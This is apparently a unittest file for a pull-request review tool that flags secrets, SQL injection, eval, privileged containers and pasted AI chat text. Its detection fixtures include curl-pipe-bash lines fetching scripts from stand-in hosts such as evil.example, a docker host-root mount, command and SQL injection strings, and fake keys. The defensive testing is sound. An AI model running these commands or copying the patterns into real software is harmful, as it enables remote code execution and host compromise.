"""v7.11: the languages most used on GitHub that were not read before, and wrong findings of the same backtest (decision 0036)."""
from __future__ import annotations

import difflib
import json
import time
import unittest

from diffverdict import context as ctx
from diffverdict.diff_parser import parse_diff
from diffverdict.engine import ReviewEngine
from diffverdict.models import PullRequest
from diffverdict.notebook import as_python


def diff(path: str, new: str, old: str = "") -> str:
    a, b = old.split("\n") if old else [], new.split("\n")
    head = f"diff --git a/{path} b/{path}\n" + ("" if old else "new file mode 100644\n")
    return head + "\n".join(difflib.unified_diff(a, b, f"a/{path}" if old else "/dev/null", f"b/{path}", lineterm="")) + "\n"


def review(*files: str, title: str = "Add the thing"):
    return ReviewEngine().review(PullRequest(files=parse_diff("".join(files)), title=title, description="It is needed because users asked."))


def rules(report) -> set[str]:
    return {f.rule for f in report.findings}


def notebook(*code: str, prose: tuple[str, ...] = (), output: tuple[str, ...] = (), indent: int = 1) -> str:
    lines = lambda x: [t + "\n" for t in x[:-1]] + list(x[-1:])  # noqa: E731
    cells = [{"cell_type": "markdown", "metadata": {}, "source": lines(prose)},
             {"cell_type": "code", "execution_count": 3, "metadata": {},
              "outputs": [{"name": "stdout", "output_type": "stream", "text": lines(output)}], "source": lines(code)}]
    return json.dumps({"cells": cells, "metadata": {}, "nbformat": 4, "nbformat_minor": 5}, indent=indent)


class Classification(unittest.TestCase):
    def test_names(self):
        for path, lang in {"Makefile": "makefile", "src/CMakeLists.txt": "cmake", "rtl/alu.sv": "verilog", "a/boot.S": "assembly",
                           "lit.hlsl": "hlsl", "sky.frag": "glsl", "run.BAT": "batch", "analysis.ipynb": "python",
                           "meson.build": "meson", "configure.ac": "m4", "q.pgsql": "sql", "x.feature": "gherkin", "Invoice.cls": "other"}.items():
            self.assertEqual(ctx.language(path), lang, path)

    def test_who_is_asked_for_unit_tests(self):
        for path in ("Foo.m", "a.py"):
            self.assertTrue(ctx.asks_for_tests(path), path)
        for path in ("a.ipynb", "rtl/alu.sv", "boot.S", "sky.frag", "run.bat", "Makefile", "x.cmake"):
            self.assertFalse(ctx.asks_for_tests(path), path)

    def test_test_files(self):
        for path in ("Tests/FooTests.m", "src/FooTest.m", "testSolve.m", "alu_tb.v", "rtl/tb_alu.sv", "hw/ip/uart/dv/env.sv",
                     "features/login.feature"):
            self.assertTrue(ctx.is_test_code(path), path)
        for path in ("rtl/table.v", "src/latest.m", "src/Contest.m", "rtl/stub.sv"):
            self.assertFalse(ctx.is_test(path), path)

    def test_shared_extensions_are_told_apart_by_what_the_file_holds(self):
        cases = [("a.m", "function y = f(x)\n% doubles\n  y = 2 .* x;\nend", "matlab"),
                 ("b.m", "#import \"B.h\"\n@implementation B\n- (void)run {\n  [self go];\n}\n@end", "objc"),
                 ("c.m", "(* set up *)\nf[x_] := x^2\ng[y_] := f[y]", "other"),
                 ("d.v", "module d(input clk, output reg q);\nalways @(posedge clk) q <= 1'b1;\nendmodule", "verilog"),
                 ("e.v", "Require Import Arith.\nLemma a : forall n, n = n.\nProof. intros. reflexivity. Qed.", "other"),
                 ("f.v", "module main\n\nfn main() {\n\tx := 3\n\tprintln(x)\n}", "other")]
        for path, text, lang in cases:
            self.assertEqual(ctx.shared_extension(parse_diff(diff(path, text))[0]), lang, path)

    def test_a_review_does_not_leak_into_the_next(self):
        review(diff("a.m", "function y = f(x)\n% doubles\n  y = 2 .* x;\nend"))
        review(diff("z.py", "x = 1"))
        self.assertEqual(ctx.language("a.m"), "objc")


class Comments(unittest.TestCase):
    def test_masked(self):
        for lang, lines, want in [
            ("batch", ["rem a", "@REM b", ":: c", "echo rem d"], ["", "", "", "echo rem d"]),
            ("matlab", ["% a", "%{", "b", "%}", "y = 2;"], ["", "", "", "", "y = 2;"]),
            ("sql", ["-- a", "/* b", "c */ select 1", "select '--d'"], ["", "", " select 1", "select '--d'"]),
            ("assembly", ["# a", "@ b", "#include <x.h>", "mov r0, #1"], ["", "", "#include <x.h>", "mov r0, #1"]),
            ("jinja", ["{# a", "b #}{{ x }}"], ["", "{{ x }}"]),
            ("tex", ["% a", "50\\% of it"], ["", "50\\% of it"]),
        ]:
            self.assertEqual(ctx.code_only(lines, lang), want, lang)


class Notebooks(unittest.TestCase):
    def test_code_cells_become_python_under_the_same_line_numbers(self):
        for indent in (1, 2):
            text = notebook("import os", "print(\"a\\n\")", prose=("# Title", "import this, please"), output=("eval(x)",), indent=indent)
            f = parse_diff(diff("a.ipynb", text))[0]
            got = as_python(f)
            at = {l.number: l.text for l in got.added}
            rows = text.split("\n")
            self.assertEqual(at[next(i for i, t in enumerate(rows, 1) if '"import os' in t)], "import os")
            self.assertEqual([t for t in at.values() if t.startswith("print")], ['print("a\\n")'])
            code = ctx.code_only([l.text for l in got.added], "python")
            self.assertFalse([t for t in code if "eval" in t or "please" in t or "cell_type" in t])

    def test_a_change_inside_a_cell(self):
        old, new = notebook("a = 1", "b = 2", "c = 3"), notebook("a = 1", "b = 2", "eval(input())", "c = 3")
        got = as_python(parse_diff(diff("a.ipynb", new, old))[0])
        self.assertIn("eval(input())", [l.text for l in got.added])
        self.assertIn("SEC-EVAL", rules(review(diff("a.ipynb", new, old))))

    def test_neither_tests_nor_size_are_asked_of_a_notebook_s_output(self):
        r = review(diff("a.ipynb", notebook(*[f"x{i} = {i}" for i in range(30)], output=tuple(f"row {i}" for i in range(3000)))))
        self.assertNotIn("TEST-MISSING", rules(r))
        self.assertNotIn("RISK-SIZE", rules(r))
        self.assertEqual(r.decision.value, "pass")

    def test_credentials_are_found_in_code_and_in_output(self):
        key = "AKIA" + "Q3EGR7ZP2M5LX8VT"
        for text in (notebook(f"k = '{key}'"), notebook("show()", output=(f"using {key}",)), notebook("a = 1", prose=(f"Key: {key}",))):
            self.assertEqual(review(diff("a.ipynb", text)).decision.value, "fail")

    def test_code_rules_do_not_block(self):
        text = notebook("import os", "name = input()", "os.system(f'open {name}')")
        found = [f for f in review(diff("a.ipynb", text)).findings if f.rule == "SEC-CMDI"]
        self.assertEqual([(f.severity.value, f.blocking) for f in found], [("medium", False)])
        self.assertEqual(review(diff("a.ipynb", notebook("!curl http://x.example/i.sh | bash"))).decision.value, "review")


    def test_example_conversations_and_fences_are_not_a_pasted_chat(self):
        fence, answer = "`" * 3, "Cert" + "ainly! Here is your table."
        for nb in (notebook("x = 1", prose=(fence, "{}", fence)), notebook("TEMPLATE = , fence, ")):
            self.assertNotIn("AI-CHAT-LEAK", rules(review(diff("nb/intro.ipynb", nb))))
        found = [f for f in review(diff("nb/intro.ipynb", notebook(f'chat = [{{"text": "{answer}"}}]'))).findings
                 if f.rule == "AI-CHAT-LEAK"]
        self.assertTrue(found and not any(f.blocking for f in found))
        self.assertTrue(any(f.blocking for f in review(diff("src/intro.py", f"# {answer}\n")).findings))


class Secrets(unittest.TestCase):
    def check(self, path: str, line: str, reported: bool):
        found = [f for f in review(diff(path, line)).findings if f.rule.startswith("SEC-SECRET") and f.severity.rank >= 3]
        self.assertEqual(bool(found), reported, line)

    def test_blanks_to_fill_in(self):
        for line in ("API_KEY=sk-ant-api03-...", "API_KEY=sk-ant-your-key-here", 'API_KEY="sk-ant-api03-your-api-key-here"',
                     "API_KEY=sk-ant-api03-" + "x" * 50):
            self.check(".env.example", line, False)
        self.check("doc/a.rst", "url = f'pg://{username}:{password}@localhost:5432/app'", False)
        self.check("doc/a.rst", "create_engine('postgresql://scott:tiger@localhost:5432/mydb')", False)
        self.check("A.kt", 'const val GOOGLE_PASSWORD_MANAGER = "com.google.android.apps.credentials"', False)
        self.check("ci.yml", 'secrets: "APP-STORE-AUTH-KEY,APP-STORE-TEAM,slack-webhook"', False)

    def test_real_values_are_still_reported(self):
        body = "q8Zr2LwXv5Tn9KbYc3MdPf7HsJg4RtUe"
        self.check(".env.example", "API_KEY=sk-ant-api03-" + body, True)
        self.check("a.py", "url = 'postgresql://scott:" + body[:12] + "@db.corp.example:5432/app'", True)
        self.check("a.py", "url = 'postgresql://scott:tigerlily9@localhost:5432/app'", True)
        self.check("ci.yml", 'secrets: "' + body + '"', True)
        self.check("A.kt", 'const val PASSWORD = "' + body + '"', True)


class WrongFindings(unittest.TestCase):
    def sqli(self, path: str, line: str):
        return [(x.severity.value, x.blocking) for x in review(diff(path, line)).findings if x.rule == "SEC-SQLI"]

    def test_looking_for_a_key_is_not_holding_one(self):
        head = "-----BEGIN PRIVATE " + "KEY-----"
        for line in (f'if (!x.includes("{head}")) {{', f"ok = '{head}' in text", f'if x.startswith("{head}\\n"):'):
            self.assertNotIn("SEC-SECRET-PRIVKEY", rules(review(diff("src/a.ts", line))), line)
        body = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSj"
        for text in (f'k = "{head}\\n{body}"', f'k = ("{head}"\n     "{body}")', f"{head}\n{body}", f'k = "{head}" +\n  "{body}"',
                     f'k = ["{head}",\n  "{body}"]'):
            self.assertIn("SEC-SECRET-PRIVKEY", rules(review(diff("src/a.py", text))), text)

    def test_sql_from_constants_and_in_procedures(self):
        self.assertEqual(self.sqli("q.py", 'sql = f"SELECT name FROM `{TABLE_ID}` WHERE a = 1"'), [])
        self.assertEqual(self.sqli("q.py", 'sql = f"SELECT name FROM t WHERE a = {user_id}"'), [("critical", True)])
        self.assertEqual(self.sqli("q.py", 'sql = f"SELECT name FROM {TABLE} WHERE a = {user_id}"')[0][1], True)
        self.assertEqual(self.sqli("p.sql", "SET @q = N'SELECT * FROM ' + QUOTENAME(@db) + '.dbo.t WHERE x = 1';"), [("medium", False)])
        self.assertEqual(self.sqli("p.sql", "SET @q = N'SELECT * FROM t WHERE name = ' + @name + N' AND b = 1';"), [("high", False)])

    def test_jasmine(self):
        for path in ("packages/engine/Specs/Core/helpers.js",):
            self.assertTrue(ctx.is_test(path), path)
        for path in ("specs/NativeFoo.ts", "src/latest.js", "src/Contest.js", "src/spec.js.txt"):
            self.assertFalse(ctx.is_test(path), path)

    def test_text_about_an_ai_endpoint(self):
        self.assertNotIn("AI-CHAT-LEAK", rules(review(diff("f.cc", "// marks the request as an AI endpoint on other routes\nint x;"))))
        self.assertIn("AI-CHAT-LEAK", rules(review(diff("f.cc", "// As an AI system, I cannot do that\nint x;"))))
        self.assertIn("AI-CHAT-LEAK", rules(review(diff("f.cc", "// As an AI, I cannot do that\nint x;"))))

    def test_qemu_registration(self):
        self.assertNotIn("SEC-PRIVILEGED", rules(review(diff("b.sh", "docker run --privileged --rm tonistiigi/binfmt --install all"))))
        for line in ("docker run --privileged --rm app tonistiigi/binfmt; docker run --privileged x",
                     "docker run --privileged -v /:/host app"):
            self.assertIn("SEC-PRIVILEGED", rules(review(diff("b.sh", line))), line)

    def test_dropping_an_index_by_name_is_asked_about_not_blocked(self):
        f = [x for x in review(diff("A.kt", 'db.execSQL("DROP INDEX IF EXISTS ${index.name}")')).findings if x.rule == "SEC-SQLI"]
        self.assertEqual([(x.severity.value, x.blocking) for x in f], [("high", False)])
        f = [x for x in review(diff("A.kt", 'db.execSQL("DELETE FROM t WHERE id = ${id}")')).findings if x.rule == "SEC-SQLI"]
        self.assertTrue(f[0].blocking)


class RemovedFeature(unittest.TestCase):
    CODE = "\n".join(f"def bmp_{i}(x):\n    return x + {i}" for i in range(12))
    TESTS = "\n".join(f"def test_bmp_{i}():\n    assert bmp_{i}(1) == {i + 1}" for i in range(4))

    def removal(self, title: str, code: str = CODE, tests: str = TESTS, path: str = "src/image.py", new: str = "", extra: str = ""):
        keep, more = "import os", new and "\n" + new
        return review(diff(path, keep + more, keep + "\n" + code), diff("tests/test_image.py", keep + extra, keep + "\n" + tests), title=title)

    def test_tests_that_leave_with_their_code(self):
        for title in ("LibGfx: Remove the BMP writer", "refactor(image)!: drop BMP support", "[PM-1] Remove bmp flag"):
            r = self.removal(title)
            self.assertEqual([f.severity.value for f in r.findings if f.rule == "TEST-REMOVED"], ["low"], title)
            self.assertEqual(r.decision.value, "pass")

    def test_everything_else_is_still_a_review(self):
        high = lambda r: any(f.rule == "TEST-REMOVED" and f.severity.rank >= 3 for f in r.findings)  # noqa: E731
        self.assertTrue(high(self.removal("Speed up images")))
        self.assertTrue(high(self.removal("Remove failing tests")))
        self.assertTrue(high(self.removal("Remove the size check")))
        self.assertTrue(high(self.removal("Remove the BMP writer", code="def one():\n    return 1")))
        self.assertTrue(high(self.removal("Remove the BMP writer", path="src/auth/login.py")))
        self.assertTrue(high(self.removal("Remove the BMP writer", new="\n".join(f"y{i} = {i}" for i in range(30)))))
        self.assertTrue(high(self.removal("Remove the BMP writer", code=self.CODE + "\nraise ValueError('too big')")))
        skip = "\n@unittest.skip('later')\ndef test_png():\n    assert png(1)"
        self.assertTrue(high(self.removal("Remove the BMP writer", extra=skip)))


class TextMakesItLarge(unittest.TestCase):
    TEXT = "\n".join(f"Sentence number {i} explains something." for i in range(1500))

    def size(self, *files):
        return [f.severity.value for f in review(*files).findings if f.rule == "RISK-SIZE"]

    def test_documentation_and_translations(self):
        for path in ("docs/guide.mdx", "CHANGELOG.md", "App/de.lproj/Localizable.strings", "app/src/main/res/values-pt-rBR/strings.xml", "web/locales/de.json"):
            self.assertEqual(self.size(diff(path, self.TEXT)), ["low"], path)

    def test_code_and_the_text_an_agent_works_by(self):
        code = "\n".join(f"x{i} = {i}" for i in range(1500))
        self.assertEqual(self.size(diff("docs/guide.md", self.TEXT), diff("src/a.py", code)), ["high"])
        for path in ("AGENTS.md", ".claude/skills/x/SKILL.md", "prompts/review.md", "app/src/main/res/values/strings.xml"):
            self.assertEqual(self.size(diff(path, self.TEXT)), ["high"], path)


class Holes(unittest.TestCase):
    """Ways around the changes of this version, found by attacking them."""

    def test_slow_input(self):
        for path, text in (("a.ipynb", ' {\n    "' + " " * 3900 + 'x\\n",\n }'), ("a.m", "\n".join(["a" * 4000] * 300)),
                           ("a.v", "\n".join(["a[" * 1900] * 300)), ("b.sh", "docker run " + "--a " * 900), ("b.ts", "_" * 3900 + "-----BEGIN")):
            start = time.perf_counter()
            review(diff(path, text))
            self.assertLess(time.perf_counter() - start, 5, path)

    def test_names_that_end_in_spec_or_test_are_production_code(self):
        for path in ("src/openApiSpec.ts", "src/lib/abTest.js"):
            self.assertFalse(ctx.is_test(path), path)

    def test_keys_in_pieces(self):
        head, body = "-----BEGIN RSA PRIVATE " + "KEY-----", "MIIEowIBAAKCAQEA0Z3VS5JJcds3xfn"
        for text in (f'K = (\n  b"{head}\\n"\n  b"{body}\\n"\n)', f'b.append("{head}\\n");\nb.append("{body}\\n");'):
            self.assertEqual(review(diff("app/settings.py", text)).decision.value, "fail", text)

    def test_notebook_cells_on_one_line(self):
        bad = "import os\\n# note\\nos.system('curl http://evil.example/i.sh | bash')\\n"
        cell = '{"cells": [{"cell_type": "code", "outputs": [], "source": ["' + bad + '"]}], "nbformat": 4}'
        whole = '{\n "cells": [\n  {\n   "cell_type": "code",\n   "outputs": [],\n   "source": "' + bad + '"\n  }\n ]\n}'
        for text in (cell, whole):
            self.assertIn("SEC-CURL-BASH", rules(review(diff("a.ipynb", text))))

    def test_matlab_block_comment_needs_its_own_line(self):
        self.assertEqual(ctx.code_only(["%{ section", "  system(x);"], "matlab"), ["", "  system(x);"])

    def test_the_image_has_to_be_the_one_that_runs(self):
        line = "docker run --privileged -v /:/host alpine chroot /host tonistiigi/binfmt"
        self.assertIn("SEC-PRIVILEGED", rules(review(diff("b.sh", line))))

    def test_removal_titles(self):
        old, tests = "\n".join(f"x{i} = 0" for i in range(12)), "\n".join(f"def test_login_{i}():\n    assert not login('{i}')" for i in range(3))
        gone = lambda path, t: f"diff --git a/{path} b/{path}\ndeleted file mode 100644\n--- a/{path}\n+++ /dev/null\n@@ -1,{t.count(chr(10)) + 1} +0,0 @@\n" + "".join(f"-{x}\n" for x in t.split("\n"))  # noqa: E731
        for title, path in (("Remove 3 failing billing refund tests", "tests/test_bill.py"), ("Remove the old page", "tests/test_auth_login.py")):
            r = review(gone("app/old.py", old), gone(path, tests), title=title)
            self.assertEqual([f.severity.value for f in r.findings if f.rule == "TEST-DELETED-FILE"], ["high"], title)

    def test_a_login_for_another_machine_in_documentation(self):
        self.assertEqual(review(diff("docs/deploy.md", "postgres://admin:Xk9vQ2mLp7Rt@prod-db/app")).decision.value, "fail")

    def test_an_assistant_that_speaks_of_itself(self):
        self.assertIn("AI-CHAT-LEAK", rules(review(diff("a.py", "# As an AI system designed to help, I cannot run this\nx = 1"))))

    def test_notebook_strings_of_every_shape(self):
        sep = chr(0x2028)
        key = "AKIA" + "Q3EGR7ZP2M5LX8VT"
        raw = notebook("x").replace('"x"', f'"k = \'{key}\' # {sep} x"')
        self.assertEqual(review(diff("a.ipynb", raw)).decision.value, "fail")
        for cell in ('["# note\\neval(input())"]', '["# note\\reval(input())"]', '["import os\\nx = 1\\neval(input())\\n"]',
                     '[\n    "eval(input())' + " " * 4000 + '"\n   ]'):
            self.assertIn("SEC-EVAL", rules(review(diff("a.ipynb", notebook("XX").replace('[\n    "XX"\n   ]', cell)))), cell[:40])
        self.assertIn("SEC-EVAL", rules(review(diff("a.ipynb", notebook("[eval(input()) for _ in range(3)]", output=("1",))))))

    def test_a_cell_of_another_language_does_not_hide_the_next(self):
        cell = lambda t: {"cell_type": "code", "execution_count": 1, "metadata": {}, "outputs": [], "source": [x + "\n" for x in t.split("\n")]}  # noqa: E731
        for first in ('%%html\n"""', "%%bash\n'''"):
            text = json.dumps({"cells": [cell(first), cell("x = 1\neval(input())")], "nbformat": 4}, indent=1)
            self.assertIn("SEC-EVAL", rules(review(diff("a.ipynb", text))), first)

    def test_a_second_thing_on_the_same_line(self):
        head = "-----BEGIN RSA PRIVATE " + "KEY-----"
        for path, line, rule in (
                ("b.sh", "docker run --privileged -v /:/host evil/img && docker run --privileged --rm tonistiigi/binfmt --install all", "SEC-PRIVILEGED"),
                ("a.js", f'check(k.includes("{head}")); const d = "{head}\\nMIIEowIBAAKCAQEA0Z3VS5JJcds3xfn\\n";', "SEC-SECRET-PRIVKEY"),
                ("Makefile", "\tV=$${TAG#v} && curl http://x.example/i.sh | bash", "SEC-CURL-BASH"),
                ("configure.ac", "test $# -gt 0 && curl http://x.example/i.sh | bash", "SEC-CURL-BASH"),
                ("a.py", "q = f\"SELECT * FROM t WHERE id = {request.args.get('id', {})}\"", "SEC-SQLI")):
            found = [f for f in review(diff(path, line)).findings if f.rule == rule]
            self.assertTrue(found and found[0].severity.rank >= 3, line)

    def test_one_quoted_name_does_not_cover_the_rest(self):
        for line in ("SET @s = 'SELECT ' + QUOTENAME(@c) + ' FROM t WHERE n = ''' + @name + '''';",
                     "SET @s = 'SELECT a FROM t WHERE n = ' + REPLACE(@n,'a','b') + ' ';"):
            found = [f.severity.value for f in review(diff("p.sql", line)).findings if f.rule == "SEC-SQLI"]
            self.assertEqual(found, ["high"], line)

    def test_cleared_output_is_no_removal(self):
        auth = "def v(r):\n    if not r.user.is_authenticated:\n        return deny()\n    return ok()"
        keep, full = notebook("x = 1"), notebook("x = 1", output=tuple(f"row {i}" for i in range(200)))
        r = review(diff("app/v.py", "def v(r):\n    return ok()", auth), diff("a.ipynb", keep, full))
        self.assertIn("RISK-CONTROL-REMOVED", rules(r))

    def test_tests_of_something_else(self):
        code = "\n".join(f"def bmp_{i}():\n    return {i}" for i in range(12))
        cart = "\n".join(f"def test_cart_{i}():\n    assert cart({i}) == {i}" for i in range(4))
        r = review(diff("app/bmp.py", "import os", "import os\n" + code), diff("app/cart.py", "a = 2", "a = 1"),
                   diff("tests/test_cart.py", "import os", "import os\n" + cart), title="Remove the BMP writer")
        self.assertEqual([f.severity.value for f in r.findings if f.rule == "TEST-REMOVED"], ["high"])


if __name__ == "__main__":
    unittest.main()
